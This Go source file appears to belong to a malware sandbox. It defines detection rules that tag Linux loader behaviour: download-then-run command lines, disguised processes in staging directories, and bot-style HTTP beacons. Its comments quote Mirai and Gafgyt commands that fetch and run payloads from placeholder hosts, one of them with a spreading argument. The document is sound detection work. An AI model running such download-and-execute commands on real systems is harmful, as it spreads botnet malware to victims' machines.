// stager.go: ATT&CK rules for Linux first-stage loaders and stagers (#43).
//
// Why: a loader that waits for a payload it never gets matches no family rule
// (Cherry ships none: YARA rules are user data), so its whole verdict was
// one T1571. The lab's Mirai loader (800332942b91..., a 9.8 KB static ELF,
// launched from Desktop/temp, offline) scored suspicious 2; Gafgyt
// (1b9832cd...) was malicious only through its crontab and shell-profile
// writes. These rules name what a loader DOES, in attack.go's style: an
// explainable match, the evidence on the tag. tagsFor calls them:
//
//	downloadAndRun  one command line fetches a file, then runs it      T1105, T1222.002
//	maskedStager    a staging-dir process running under another name   T1036.005
//	botBeacon       an HTTP GET to a bare IP with letter parameters    T1071
//
// Invariants:
//   - Each rule is pure over one event, and the command line is read by
//     cmdchain.go, which bounds its work (guest data is hostile).
//   - Exemptions live in Go (RE2 has no lookahead), beside the rule they
//     exempt, and each has a case in attack_test.go.
//   - Weights are per ATT&CK ID (attack.go weights): a rule that needs another
//     weight than its ID carries needs another ID, hence botBeacon's T1071.
//   - A chain split over several processes (a script file's commands are one
//     process each) is not linked here: tagsFor sees one event.
package analysis

import (
	"fmt"
	"net/netip"
	"net/url"
	"path"
	"strings"
)

// procStagerTags are the loader tags of one process event. have holds what
// cmdRules already tagged: a download piped into a shell is T1105 already.
func procStagerTags(o obj, have []Tag) []Tag {
	var out []Tag
	if run, chmod := downloadAndRun(o.get("CommandLine")); run != "" {
		if !hasTag(have, tIngress) {
			out = append(out, tIngress.tag("downloads, then runs: "+run))
		}
		if chmod != "" {
			out = append(out, tPermMod.tag("makes the download executable: "+chmod))
		}
	}
	if why := maskedStager(o); why != "" {
		out = append(out, tMasquerade.tag(why))
	}
	return out
}

func hasTag(tags []Tag, t technique) bool {
	for _, g := range tags {
		if g.ID == t.id {
			return true
		}
	}
	return false
}

// === download, then run ===
//
// Basis. Mirai's loader, from its public source (loader/src/server.c), sends
// each victim's shell, one line at a time:
//
//	/bin/busybox wget http://<ip>:<port>/bins/mirai.<arch> -O - > dvrHelper; /bin/busybox chmod 777 dvrHelper; ...
//	/bin/busybox tftp -g -l dvrHelper -r mirai.<arch> <ip>; /bin/busybox chmod 777 dvrHelper; ...
//	./upnp; ./dvrHelper <id>.<arch>; ...
//
// after probing busybox for those applets (connection.c, "wget: applet not
// found"). The lab's Gafgyt (1b9832cd...) sent `wget -q -T 15
// http://<host>/l.sh -O /tmp/.s 2>/dev/null && sh /tmp/.s ssh-spread` over
// ssh to each host in known_hosts. ATT&CK T1105 lists the Linux utilities
// ("curl, scp, sftp, tftp, rsync, finger, and wget"); T1222.002's procedure
// examples are the step between: KV Botnet Activity "altered permissions on
// downloaded tools and payloads to enable execution on victim machines",
// Penquin "can add the executable flag to a downloaded file", OSX/Shlayer
// "can use the chmod utility to set a file as executable".
//
// What tags. A fetch alone tags nothing: `curl -fsSL https://host/f -o f` is
// what installers and admins do all day (downloaded tools are tagged where
// the proxy sees them: toolExt). It takes a later command of the same line
// that RUNS THE FILE THAT WAS FETCHED, by name, so `wget src.tgz && tar xzf
// src.tgz && ./configure` (a build) and `curl -LO kubectl && chmod +x kubectl
// && mv kubectl /usr/local/bin/` (an install, never run) stay clean. A chmod
// that makes that file executable adds T1222.002; with T1105's 2 the two reach
// malicious. Without the chmod (`sh /tmp/.s`) the line is suspicious, like
// the existing `curl | sh` rule.

// === a staging-dir process under another name ===
//
// Basis. The lab's Gafgyt run (1b9832cd...) dropped a byte-identical copy of
// itself at /var/tmp/.kestrelw and ran it as "dbus-daemon" and "uhttpd" (proc
// cards whose Path is /var/tmp/.kestrelw). ATT&CK T1036.005 lists the same trick:
// Cyclops Blink "can rename its running process to [kworker:0/1] to
// masquerade as a Linux kernel thread", QUIETEXIT "has attempted to change its
// name to cron upon startup".
//
// How it shows. The Linux agent names a process by its executable
// (procfs.go readProc), so ProcessName differs from the executable's name only
// on the records lineage.go reports for the sample's tree: a fork-only child
// and a comm rename (PROC_EVENT_COMM), both named by the comm the process runs
// under. The kernel gives a process the first 15 bytes of the base name it was
// exec'd by as comm (proc(5)); any other comm was set by the process itself.
// Elsewhere that proves little (an exec through a symlink or a busybox applet
// is named after the link), so the rule needs a staging dir, where legitimate
// software is rarely installed.
//
// GUARD: /tmp/.mount_ is exempt. The AppImage runtime mounts an image at
// /tmp/.mount_<name>XXXXXX and execs its AppRun there (AppImageKit
// src/runtime.c: build_mount_point, apprun_fname), and the process is named
// after what was exec'd, not after the binary behind it.
//
// Not covered, on purpose: the sample's own folder (Desktop/temp in the lab)
// is no staging dir, so Gafgyt's rename to "odhcpd" there is not tagged, nor
// are the random names Mirai gives itself (bot/main.c: unlink(args[0]), then
// rand_alphastr and prctl(PR_SET_NAME)). Both are the sample's own process,
// which this rule cannot tell from a benign sample's, and a random name is no
// "legitimate name" for T1036.005 to describe. Revisit with a lab run on the
// current agent (lineage.go reports such renames).

var stagingDirs = []string{"/tmp/", "/var/tmp/", "/dev/shm/"}

// maskedStager returns the evidence when a process runs from a staging dir
// under a name that is neither its executable's nor that name cut to the
// kernel's comm length.
func maskedStager(o obj) string {
	exe := strings.TrimSuffix(o.get("Path"), " (deleted)") // a sample that unlinks itself still ran from there
	name := o.get("ProcessName")
	if name == "" || strings.HasPrefix(exe, "/tmp/.mount_") || !inStagingDir(exe) {
		return ""
	}
	base := path.Base(exe)
	comm := base
	if len(comm) > 15 { // TASK_COMM_LEN 16, with the NUL
		comm = comm[:15]
	}
	for _, same := range []string{base, comm, stripExe(base), stripExe(comm)} {
		if name == same {
			return ""
		}
	}
	return fmt.Sprintf("%s runs as %q", trunc(exe, 80), trunc(name, 40))
}

func inStagingDir(exe string) bool {
	for _, d := range stagingDirs {
		if strings.HasPrefix(exe, d) {
			return true
		}
	}
	return false
}

// stripExe mirrors agent.baseName (collect.go), which drops ".exe" from the
// names it reports on every OS.
func stripExe(s string) string {
	if len(s) > 4 && strings.EqualFold(s[len(s)-4:], ".exe") {
		return s[:len(s)-4]
	}
	return s
}

// === a bot beacon over HTTP ===
//
// Basis. The memory dumps of the lab's Mirai loader (800332942b91...) held the
// request template `GET /?a=%s&h=%s&t=%s&p=%d HTTP/1.1`. That run was offline
// and its connection to the C2 (a bare IP, port 18084) never reached the
// proxy, so the request itself was never seen: this rule is the template's
// shape, not an observation of it. ATT&CK T1071: "Adversaries may communicate
// using OSI application layer protocols to avoid detection/network filtering
// by blending in with existing traffic". Its Web Protocols sub-technique
// (T1071.001) is the no-User-Agent rule's, at weight 2 (attack.go), so this
// one sits on the parent ID to carry its own weight.
//
// The shape: GET, the root path, a bare IP (a hard-coded server, no DNS name),
// and three or more parameters whose names are one letter each and whose
// values are short tokens. Package managers and ordinary web clients do not
// look like that (apt asks for archive paths, snapd for a host name). The one
// exemption is a request carrying Accept-Language: every browser navigation
// sends it and a bot's minimal request does not, so a person opening such a
// URL in the guest is not tagged.

const (
	beaconParamsMin = 3  // distinct single-letter parameters
	beaconValueMax  = 64 // bytes of a value: a token, not a payload
)

// botBeacon returns the evidence for a bot-shaped request, else "".
func botBeacon(o obj) string {
	if m := o.get("Method"); m != "" && !strings.EqualFold(m, "GET") {
		return ""
	}
	raw := o.get("Url")
	u, err := url.Parse(raw)
	if err != nil || (u.Path != "" && u.Path != "/") {
		return ""
	}
	if _, err := netip.ParseAddr(u.Hostname()); err != nil {
		return ""
	}
	seen := map[string]bool{}
	for _, p := range strings.Split(u.RawQuery, "&") {
		k, v, _ := strings.Cut(p, "=")
		if len(k) != 1 || !(k[0] >= 'a' && k[0] <= 'z' || k[0] >= 'A' && k[0] <= 'Z') || len(v) > beaconValueMax {
			return ""
		}
		seen[k] = true // a repeated name counts once
	}
	if len(seen) < beaconParamsMin {
		return ""
	}
	if hs, ok := parseObj(o.raw("Headers")); ok && hasHeader(hs, "Accept-Language") {
		return ""
	}
	return "bot-style beacon, a bare IP with single-letter parameters: " + trunc("GET "+raw, 100)
}
